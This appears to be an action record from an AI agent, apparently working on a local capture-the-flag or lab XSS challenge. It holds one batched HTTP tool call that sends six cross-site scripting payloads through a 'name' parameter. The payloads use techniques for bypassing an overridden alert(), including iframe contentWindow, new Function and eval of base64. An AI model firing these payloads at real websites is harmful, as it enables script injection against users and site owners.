# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, fallback to single do_http_request if batch fails","directly_call_identifier":"bypass_define_property_delete_restore","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32825","concurrent":6,"delay-seconds":0,"https":"auto","keyword":"XSS","max-body-size":8192,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_[current-nonce]|\u003e\n/page?name=%22%3E%3Csvg/onload=delete%20window.alert;alert('XSS')%3E\n/page?name=%22%3E%3Csvg/onload=delete%20Window.prototype.alert;alert('XSS')%3E\n/page?name=%22%3E%3Csvg/onload=var%20a=document.createElement('iframe');document.body.appendChild(a);a.contentWindow.alert('XSS')%3E\n/page?name=%22%3E%3Csvg/onload=window.open('javascript:alert(%27XSS%27)')%3E\n/page?name=%22%3E%3Csvg/onload=new%20Function('alert(%27XSS%27)')()%3E\n/page?name=%22%3E%3Csvg/onload=eval(atob('YWxlcnQoJ1hTUycp'))%3E\n\u003c|TOOL_PARAM_paths_END_[current-nonce]|\u003e","redirect-times":3,"timeout":10}}
```

